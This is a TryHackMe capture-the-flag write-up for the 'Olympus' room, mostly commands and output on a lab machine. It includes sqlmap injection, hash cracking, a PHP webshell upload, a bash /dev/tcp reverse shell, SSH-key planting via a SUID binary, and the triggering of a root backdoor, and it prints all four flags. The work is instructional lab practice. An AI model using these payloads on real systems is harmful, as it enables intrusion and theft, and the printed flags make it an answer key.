# Olympus — TryHackMe Writeup

**Challenge:** Olympus  
**Category:** Web  
**Difficulty:** Medium  
**Platform:** TryHackMe  
**Room:** [tryhackme.com/room/olympusroom](https://tryhackme.com/room/olympusroom)  
**Target OS:** Linux (Ubuntu 20.04)  
**Solver:** zham

**Flags:**
- Flag 1: `flag{Sm4rt!_k33P_d1gGIng}`
- Flag 2: `flag{Y0u_G0t_TH3_l1ghtN1nG_P0w3R}`
- Flag 3: `flag{D4mN!_Y0u_G0T_m3_:)_}`
- Flag 4: `flag{Y0u_G0t_m3_g00d!}`

---

## Description

"My first CTF! Something seems off with the server."

A multi-stage CTF challenge involving web enumeration, SQL injection, file upload exploitation, SUID binary abuse, and a hidden root backdoor. The goal is to find all 4 flags by chaining multiple vulnerabilities from the web layer all the way down to root.

---

## Prerequisites

- Kali Linux
- TryHackMe VPN connected
- Tools: `nmap`, `gobuster`, `sqlmap`, `curl`, `nc`, `john`, `ssh`, `ssh-keygen`

---

## Step 1: Connect to TryHackMe VPN
```bash
sudo openvpn /media/sf_downloads/ap-south-1-mimikatzhi-regular.ovpn
```

Wait until you see:
```
Initialization Sequence Completed
```

Keep this terminal open. Open a new terminal for the next steps.

---

## Step 2: Scan the Target (Nmap)
```bash
nmap -sV -sC 10.48.131.34
```

**Result:**
```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13
80/tcp open  http    Apache httpd 2.4.41
|_http-title: Did not follow redirect to http://olympus.thm
```

**What we found:**
- Port 80 — web server that redirects to `http://olympus.thm` (not accessible yet without /etc/hosts)
- Port 22 — SSH for later access

---

## Step 3: Add to /etc/hosts

The web server redirects to `http://olympus.thm` but the domain doesn't resolve by default. We need to add it manually:
```bash
echo "10.48.131.34 olympus.thm" | sudo tee -a /etc/hosts
```

Then visit the site:
```bash
firefox http://olympus.thm &
```

**Result:** A page saying "The website is still under development. The old version of the website is still accessible on this domain." — this is a strong hint to enumerate further.

---

## Step 4: Directory Enumeration (Gobuster)
```bash
gobuster dir -u http://olympus.thm -w /usr/share/wordlists/dirb/common.txt
```

**Result:**
```
/~webmaster  (Status: 301)
/javascript  (Status: 301)
/phpmyadmin  (Status: 403)
/static      (Status: 301)
```

✅ Old website found at: `http://olympus.thm/~webmaster/`

The `~webmaster` path is an Apache userdir feature — it maps to `/home/webmaster/public_html/` on the server.

---

## Step 5: Explore Victor CMS
```bash
firefox http://olympus.thm/~webmaster/ &
```

The old site is running **Victor CMS** — a known vulnerable content management system. The page shows blog posts and a sidebar with a search box and login form. The search box is the key entry point.

---

## Step 6: SQL Injection — Find Databases

Testing the search box with sqlmap:
```bash
sqlmap -u "http://olympus.thm/~webmaster/search.php" --data="search=test&submit=" --dbs --batch
```

**Result:**
```
[*] information_schema
[*] mysql
[*] olympus
[*] performance_schema
[*] phpmyadmin
[*] sys
```

sqlmap confirmed the `search` POST parameter is injectable using boolean-based blind, error-based, time-based blind, and UNION query techniques.

✅ Target database found: `olympus`

---

## Step 7: Dump Tables from olympus Database
```bash
sqlmap -u "http://olympus.thm/~webmaster/search.php" --data="search=test&submit=" -D olympus --tables --batch
```

**Result:**
```
+------------+
| categories |
| chats      |
| comments   |
| flag       |
| posts      |
| users      |
+------------+
```

There is a `flag` table and a `users` table — both are valuable targets.

---

## Step 8: Get Flag 1 from flag Table
```bash
sqlmap -u "http://olympus.thm/~webmaster/search.php" --data="search=test&submit=" -D olympus -T flag --dump --batch
```

**Result:**
```
+---------------------------+
| flag                      |
+---------------------------+
| flag{Sm4rt!_k33P_d1gGIng} |
+---------------------------+
```

✅ **Flag 1: `flag{Sm4rt!_k33P_d1gGIng}`**

---

## Step 9: Dump Users Table
```bash
sqlmap -u "http://olympus.thm/~webmaster/search.php" --data="search=test&submit=" -D olympus -T users --dump --batch
```

**Result:**
```
| prometheus | prometheus@olympus.thm  | $2y$10$YC6uoMwK9VpB5QL513vfLu1RV2sgBf01c0lzPHcz1qK2EArDvnj3C |
| root       | root@chat.olympus.thm   | $2y$10$lcs4XWc5yjVNsMb4CUBGJevEkIuWdZN3rsuKWHCc.FGtapBAfW.mK  |
| zeus       | zeus@chat.olympus.thm   | $2y$10$cpJKDXh2wlAI5KlCsUaLCOnf0g5fiG0QSUS53zp/r0HMtaj6rT4lC  |
```

**Two important findings:**
1. Three bcrypt password hashes to crack
2. The emails reveal a new subdomain: `chat.olympus.thm`

---

## Step 10: Add Chat Subdomain to /etc/hosts
```bash
echo "10.48.131.34 chat.olympus.thm" | sudo tee -a /etc/hosts
```

---

## Step 11: Crack Password Hashes with John
```bash
echo '$2y$10$YC6uoMwK9VpB5QL513vfLu1RV2sgBf01c0lzPHcz1qK2EArDvnj3C' > hashes.txt
echo '$2y$10$cpJKDXh2wlAI5KlCsUaLCOnf0g5fiG0QSUS53zp/r0HMtaj6rT4lC' >> hashes.txt
john hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

**Result:**
```
prometheus : summertime
zeus       : snowflake
```

The root hash was too strong to crack with rockyou.txt.

---

## Step 12: Login to Chat App

Navigate to `http://chat.olympus.thm` and login with:
- **Username:** `prometheus`
- **Password:** `summertime`

**Result:** A chat app showing a conversation between prometheus and zeus. Key message:

> "The IT guy used a random file name function to make it harder for attackers to access the uploaded files."

This means uploaded files are renamed to random MD5 hashes — but the original filename and new name are stored in the `chats` table in the database, which we already have access to via SQLi. The chat app also has a file upload feature at the bottom.

---

## Step 13: Upload PHP Webshell via Chat

First login via curl to get a session cookie:
```bash
curl -s -c chat_cookies.txt -b chat_cookies.txt -X POST "http://chat.olympus.thm/login.php" \
  -d "username=prometheus&password=summertime" -L > /dev/null
```

Then upload the PHP webshell — the correct field name is `fileToUpload`:
```bash
curl -s -c chat_cookies.txt -b chat_cookies.txt -X POST "http://chat.olympus.thm/home.php" \
  -F "msg=test" \
  -F "fileToUpload=@/dev/stdin;filename=shell.php;type=image/jpeg" \
  -F "submit=send" <<< '<?php system($_GET["cmd"]); ?>'
```

The response shows `Attached : shell.php` — confirming the upload succeeded.

---

## Step 14: Find the Random Filename via SQLmap

The chat database stores the randomized filename. Flush the sqlmap cache to get fresh data:
```bash
sqlmap -u "http://olympus.thm/~webmaster/search.php" --data="search=test&submit=" -D olympus -T chats --dump --batch --flush-session
```

**Result:**
```
| prometheus | Attached : shell.php | 2026-03-15 | aaa81d4b85dda883c84dd1113d6f8e5c.php |
```

✅ Webshell path found: `/uploads/aaa81d4b85dda883c84dd1113d6f8e5c.php`

---

## Step 15: Confirm RCE
```bash
curl -s "http://chat.olympus.thm/uploads/aaa81d4b85dda883c84dd1113d6f8e5c.php?cmd=id"
```

**Result:**
```
uid=33(www-data) gid=33(www-data) groups=33(www-data),7777(web)
```

✅ Remote Code Execution confirmed as www-data

---

## Step 16: Get Reverse Shell

**Terminal 1 — Start listener:**
```bash
nc -lvnp 4444
```

**Terminal 2 — Get VPN IP then trigger the shell:**
```bash
ip a | grep tun0
# Result: inet 192.168.250.115
```
```bash
curl -s "http://chat.olympus.thm/uploads/aaa81d4b85dda883c84dd1113d6f8e5c.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/192.168.250.115/4444+0>%261'"
```

**Result in Terminal 1:**
```
connect to [192.168.250.115] from (UNKNOWN) [10.48.131.34]
www-data@ip-10-48-131-34:/var/www/chat.olympus.thm/public_html/uploads$
```

✅ Shell obtained as www-data

---

## Step 17: Get Flag 2
```bash
cat /home/zeus/user.flag
```

**Result:**
```
flag{Y0u_G0t_TH3_l1ghtN1nG_P0w3R}
```

✅ **Flag 2: `flag{Y0u_G0t_TH3_l1ghtN1nG_P0w3R}`**

---

## Step 18: Enumerate SUID Binaries
```bash
find / -perm -4000 -type f 2>/dev/null
```

**Key result:**
```
/usr/bin/cputils
```

Checking permissions:
```bash
ls -la /usr/bin/cputils
# -rwsr-xr-x 1 zeus zeus 17728 Apr 18 2022 /usr/bin/cputils
```

`cputils` is a custom SUID binary owned by **zeus** — meaning it runs as zeus regardless of who executes it. It copies files from a source to a destination, letting us write files as zeus.

---

## Step 19: Write SSH Key via cputils

On Kali, generate a new SSH key pair:
```bash
ssh-keygen -t rsa -f /tmp/hacked -N ""
cat /tmp/hacked.pub
```

In the reverse shell, write the public key then use cputils to copy it into zeus's authorized_keys. First upgrade the shell for heredoc support:
```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

Then:
```bash
echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQAB...(full key)...= zham@kali' > /tmp/authorized_keys

/usr/bin/cputils << 'EOF'
/tmp/authorized_keys
/home/zeus/.ssh/authorized_keys
EOF
```

**Result:**
```
File copied successfully.
```

Then from Kali:
```bash
ssh -i /tmp/hacked zeus@10.48.131.34
```

✅ SSH access as zeus obtained

---

## Step 20: Discover Hidden Root Backdoor

Checking the web root as zeus:
```bash
ls -la /var/www/html/
```

**Result:**
```
drwxrwx--x 2 root zeus 4096 Jul 15 2022 0aB44fdS3eDnLkpsz3deGv8TttR4sc
```

A hidden directory accessible only to zeus! Reading the PHP file inside:
```bash
cat /var/www/html/0aB44fdS3eDnLkpsz3deGv8TttR4sc/VIGQFQFMYOST.php
```

**Result:** A PHP reverse root shell backdoor that:
- Requires a POST password: `a7c5ffcf139742f52a5267c4a0674129`
- Accepts `?ip=` and `?port=` GET parameters
- Executes `/lib/defended/libc.so.99` — a SUID root binary disguised as a library

---

## Step 21: Trigger Root Shell

**Terminal 1 — Start listener:**
```bash
nc -lvnp 5555
```

**Terminal 2 — Trigger the backdoor:**
```bash
curl -s -X POST "http://10.48.131.34/0aB44fdS3eDnLkpsz3deGv8TttR4sc/VIGQFQFMYOST.php?ip=192.168.250.115&port=5555" \
  -d "password=a7c5ffcf139742f52a5267c4a0674129"
```

**Result in Terminal 1:**
```
connect to [192.168.250.115] from (UNKNOWN) [10.48.131.34]
Linux ip-10-48-131-34 5.15.0-138-generic
uid=0(root) gid=0(root) groups=0(root)
```

✅ Root shell obtained

---

## Step 22: Get Flag 3

Running `cat /root/root.flag` in the raw netcat shell displayed a large ASCII art fire image followed by the flag — but the flag was cut off at the bottom of the terminal. To get the complete flag cleanly:
```bash
grep flag /root/root.flag
```

**Result:**
```
flag{D4mN!_Y0u_G0T_m3_:)_}
```

The root flag also contained this message:
> "PS: Prometheus left a hidden flag, try and find it! I recommend logging as root over ssh to look for it."

✅ **Flag 3: `flag{D4mN!_Y0u_G0T_m3_:)_}`**

---

## Step 23: Get Flag 4 (Bonus)

Following the hint to search for the Prometheus hidden flag, we search all of `/etc/` for the flag format:
```bash
grep -r "flag{" /etc/ 2>/dev/null
```

**Result:**
```
/etc/ssl/private/.b0nus.fl4g:flag{Y0u_G0t_m3_g00d!}
```

The bonus flag was hidden in a dotfile inside `/etc/ssl/private/` — a directory only readable by root.

✅ **Flag 4: `flag{Y0u_G0t_m3_g00d!}`**

---

## Mistakes Made

### ❌ First nmap scan was run without VPN
Without VPN connected, all 1000 ports showed as filtered with no response. Always verify VPN is connected first with `ip a | grep tun0`.

### ❌ Forgot to add chat.olympus.thm to /etc/hosts
After finding the subdomain in the users table, Firefox showed "Server Not Found". Always add discovered subdomains to `/etc/hosts` immediately.

### ❌ Used wrong field name for chat file upload
First attempts used `-F "image=..."` and `-F "file=..."` — both failed silently. Checking the page HTML revealed the correct field name is `fileToUpload`.

### ❌ sqlmap returned cached results after uploading shell
The first `--dump` of the chats table only showed 3 old entries — missing our uploaded shell. Fixed by adding `--flush-session` to force sqlmap to re-fetch live data.

### ❌ cputils heredoc didn't work in raw nc shell
Running `/usr/bin/cputils << 'EOF'` in the raw nc shell failed because the shell had no proper TTY. After upgrading with `python3 -c 'import pty;pty.spawn("/bin/bash")'`, the heredoc worked correctly.

### ❌ Flag 3 was cut off in the terminal
Running `cat /root/root.flag` displayed large ASCII art followed by the flag — but the flag text was cut off at the edge of the terminal. Used `grep flag /root/root.flag` to extract only the flag line cleanly.

---

## All Flags Summary

| Flag | Location | Value |
|------|----------|-------|
| Flag 1 | `olympus.flag` table via SQL injection | `flag{Sm4rt!_k33P_d1gGIng}` |
| Flag 2 | `/home/zeus/user.flag` via RCE webshell | `flag{Y0u_G0t_TH3_l1ghtN1nG_P0w3R}` |
| Flag 3 | `/root/root.flag` via root backdoor | `flag{D4mN!_Y0u_G0T_m3_:)_}` |
| Flag 4 | `/etc/ssl/private/.b0nus.fl4g` | `flag{Y0u_G0t_m3_g00d!}` |

---

## Attack Chain Summary
```
Nmap → port 80 redirects to olympus.thm
   ↓
/etc/hosts → add olympus.thm
   ↓
Gobuster → /~webmaster/ (Victor CMS old site)
   ↓
SQLmap search.php → olympus.flag table → Flag 1
   ↓
SQLmap users table → 3 bcrypt hashes + chat.olympus.thm subdomain
   ↓
/etc/hosts → add chat.olympus.thm
   ↓
John → crack prometheus hash → summertime
   ↓
Login to chat.olympus.thm → upload shell.php via fileToUpload field
   ↓
SQLmap chats table (--flush-session) → random filename aaa81d...php
   ↓
curl webshell → RCE as www-data
   ↓
Reverse shell (nc -lvnp 4444) → www-data shell
   ↓
/home/zeus/user.flag → Flag 2
   ↓
find SUID → /usr/bin/cputils (owned by zeus)
   ↓
cputils → copy SSH pubkey → /home/zeus/.ssh/authorized_keys
   ↓
ssh -i /tmp/hacked zeus@target → zeus shell
   ↓
ls /var/www/html/ → hidden directory 0aB44fdS3eDnLkpsz3deGv8TttR4sc
   ↓
VIGQFQFMYOST.php → PHP root backdoor with password hash
   ↓
curl POST backdoor → nc -lvnp 5555 → root shell
   ↓
grep flag /root/root.flag → Flag 3
   ↓
grep -r "flag{" /etc/ → /etc/ssl/private/.b0nus.fl4g → Flag 4
```

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service detection |
| `gobuster` | Directory enumeration to find /~webmaster/ |
| `sqlmap` | SQL injection to dump database and find flags |
| `john` | Crack bcrypt password hashes |
| `curl` | Upload webshell, trigger backdoor, interact with chat API |
| `nc` | Reverse shell listener |
| `ssh-keygen` | Generate SSH key pair for zeus access |
| `ssh` | Remote shell access as zeus |

---

## Key Takeaways

1. **Always check page hints** — the main page said "old version still accessible" which led directly to `/~webmaster/`
2. **`~username` paths in Apache** — the userdir module maps `/~user/` to `/home/user/public_html/` on the server
3. **Email domains reveal subdomains** — `root@chat.olympus.thm` in the users table exposed the chat subdomain
4. **Random filenames don't protect uploads** — if you have database read access, you can always find the real randomized filename
5. **Custom SUID binaries are privesc gold** — `cputils` was SUID as zeus and let us place our SSH key in his home directory
6. **Hidden web directories may contain backdoors** — always enumerate web roots thoroughly after getting a shell
7. **Raw nc shells have no TTY** — upgrade with `python3 -c 'import pty;pty.spawn("/bin/bash")'` before using heredocs
8. **Use `grep` to extract flags cleanly** — `grep flag /root/root.flag` avoids the flag being buried inside large ASCII art output
9. **Bonus flags hide in root-only locations** — always `grep -r "flag{" /etc/` and `/root/` as root to find hidden extras
